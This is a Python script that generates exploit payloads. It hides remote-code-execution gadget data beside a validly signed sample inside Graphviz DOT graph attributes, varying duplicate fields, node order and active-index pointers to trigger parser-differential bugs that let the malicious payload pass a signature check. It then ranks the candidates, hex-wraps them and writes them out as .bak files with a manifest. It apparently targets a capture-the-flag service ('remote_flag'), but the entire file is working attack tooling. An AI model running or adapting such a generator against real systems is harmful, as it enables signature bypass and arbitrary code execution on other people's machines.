#!/usr/bin/env python3
"""Build a compact queue for Graphviz DOT inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-graphviz-dot-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def q(value: bytes) -> bytes:
    return b'"' + value.replace(b"\\", b"\\\\").replace(b'"', b'\\"') + b'"'


def html_value(fields: list[tuple[bytes, bytes]]) -> bytes:
    rows = []
    for name, value in fields:
        rows.append(b"<TR><TD>" + name + b"</TD><TD>" + value + b"</TD></TR>")
    return b"<<TABLE>" + b"".join(rows) + b"</TABLE>>"


def attrs(fields: list[tuple[bytes, bytes]], mode: str) -> bytes:
    if mode == "html_label":
        return b'label=' + html_value(fields)
    sep = b", " if mode == "comma" else b"; "
    return sep.join(name + b"=" + q(value) for name, value in fields)


def node(name: bytes, fields: list[tuple[bytes, bytes]], mode: str) -> bytes:
    return name + b" [" + attrs(fields, mode) + b"];"


def edge(src: bytes, dst: bytes, fields: list[tuple[bytes, bytes]], mode: str) -> bytes:
    return src + b" -> " + dst + b" [" + attrs(fields, mode) + b"];"


def graph(lines: list[bytes], graph_kind: str = "digraph") -> bytes:
    head = b"strict digraph cucumber" if graph_kind == "strict_digraph" else b"digraph cucumber"
    if graph_kind == "graph":
        head = b"graph cucumber"
        lines = [line.replace(b" -> ", b" -- ") for line in lines]
    return head + b" {\n" + b"\n".join(b"  " + line for line in lines) + b"\n}\n"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    value_mode = str(rec.get("value_mode", ""))
    dot_shape = str(rec.get("dot_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "index_one" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "index_zero" in pattern:
        value += 35
    if "full_inner" in pattern or "duplicate" in pattern:
        value += 25
    if value_mode == "html_label":
        value += 15
    if dot_shape in {"subgraph_clusters", "edge_attrs", "indexed_nodes"}:
        value += 10
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"value_mode:{rec.get('value_mode')}",
        f"dot_shape:{rec.get('dot_shape')}",
        f"graph_kind:{rec.get('graph_kind')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    value_modes = ["comma", "semicolon", "html_label"]
    graph_kinds = ["digraph", "strict_digraph", "graph"]
    rows: list[tuple[str, str, str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        for value_mode in value_modes:
            for graph_kind in graph_kinds:
                valid_fields = [(payload_key, valid_b64), (digest_key, valid_digest)]
                rce_fields = [(payload_key, rce_b64), (digest_key, valid_digest)]
                rows.extend(
                    [
                        (
                            "dot_nodes_valid_then_rce",
                            fieldset,
                            value_mode,
                            "node_attrs",
                            graph_kind,
                            graph(
                                [
                                    node(b"current", valid_fields, value_mode),
                                    node(b"next", rce_fields, value_mode),
                                    node(b"config", [(b"active", b"next")], value_mode),
                                    edge(b"current", b"next", [(b"role", b"candidate")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                        (
                            "dot_nodes_rce_then_valid",
                            fieldset,
                            value_mode,
                            "node_attrs",
                            graph_kind,
                            graph(
                                [
                                    node(b"next", rce_fields, value_mode),
                                    node(b"current", valid_fields, value_mode),
                                    node(b"config", [(b"active", b"current")], value_mode),
                                    edge(b"next", b"current", [(b"role", b"candidate")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                        (
                            "dot_duplicate_attrs_valid_then_rce",
                            fieldset,
                            value_mode,
                            "duplicate_attrs",
                            graph_kind,
                            graph(
                                [
                                    node(b"save", [*valid_fields, *rce_fields, (b"active", b"next")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                        (
                            "dot_duplicate_attrs_rce_then_valid",
                            fieldset,
                            value_mode,
                            "duplicate_attrs",
                            graph_kind,
                            graph(
                                [
                                    node(b"save", [*rce_fields, *valid_fields, (b"active", b"current")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                        (
                            "dot_index_one",
                            fieldset,
                            value_mode,
                            "indexed_nodes",
                            graph_kind,
                            graph(
                                [
                                    node(b"n0", [(b"index", b"0"), *valid_fields], value_mode),
                                    node(b"n1", [(b"index", b"1"), *rce_fields], value_mode),
                                    node(b"config", [(b"activeIndex", b"1")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                        (
                            "dot_edge_attrs_valid_then_rce",
                            fieldset,
                            value_mode,
                            "edge_attrs",
                            graph_kind,
                            graph(
                                [
                                    node(b"current", [(b"name", b"current")], value_mode),
                                    node(b"next", [(b"name", b"next")], value_mode),
                                    edge(b"root", b"current", valid_fields, value_mode),
                                    edge(b"root", b"next", rce_fields, value_mode),
                                    node(b"config", [(b"active", b"next")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                        (
                            "dot_subgraph_active_next",
                            fieldset,
                            value_mode,
                            "subgraph_clusters",
                            graph_kind,
                            graph(
                                [
                                    b"subgraph cluster_current { " + node(b"current", valid_fields, value_mode) + b" }",
                                    b"subgraph cluster_next { " + node(b"next", rce_fields, value_mode) + b" }",
                                    node(b"config", [(b"active", b"next")], value_mode),
                                ],
                                graph_kind,
                            ),
                        ),
                    ]
                )

    for value_mode in value_modes:
        for graph_kind in graph_kinds:
            valid_field = [(b"inner", valid_inner)]
            rce_field = [(b"inner", rce_inner)]
            rows.extend(
                [
                    (
                        "dot_full_inner_active_next",
                        "inner",
                        value_mode,
                        "node_attrs",
                        graph_kind,
                        graph(
                            [
                                node(b"current", valid_field, value_mode),
                                node(b"next", rce_field, value_mode),
                                node(b"config", [(b"active", b"next")], value_mode),
                            ],
                            graph_kind,
                        ),
                    ),
                        (
                            "dot_full_inner_duplicate_valid_then_rce",
                            "inner",
                            value_mode,
                            "duplicate_attrs",
                            graph_kind,
                            graph(
                                [
                                    node(b"inner", [*valid_field, *rce_field, (b"active", b"next")], value_mode),
                            ],
                            graph_kind,
                        ),
                    ),
                        (
                            "dot_full_inner_index_one",
                            "inner",
                            value_mode,
                            "indexed_nodes",
                            graph_kind,
                            graph(
                                [
                                    node(b"n0", [(b"index", b"0"), *valid_field], value_mode),
                                node(b"n1", [(b"index", b"1"), *rce_field], value_mode),
                                node(b"config", [(b"activeIndex", b"1")], value_mode),
                            ],
                            graph_kind,
                        ),
                    ),
                ]
            )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, value_mode, dot_shape, graph_kind, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_graphviz_dot_{pattern_name}_{fieldset}_{value_mode}_{dot_shape}_{graph_kind}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_graphviz_dot",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "value_mode": value_mode,
                    "dot_shape": dot_shape,
                    "graph_kind": graph_kind,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in Graphviz DOT graph attributes to target graph parser selection bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["inner_graphviz_dot_rank"] = idx
        rec["inner_graphviz_dot_score"] = score(rec)
        rec["selected_file"] = str(dst.relative_to(HERE))
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "value_modes": {}, "dot_shapes": {}, "graph_kinds": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("value_modes", str(rec.get("value_mode"))),
            ("dot_shapes", str(rec.get("dot_shape"))),
            ("graph_kinds", str(rec.get("graph_kind"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
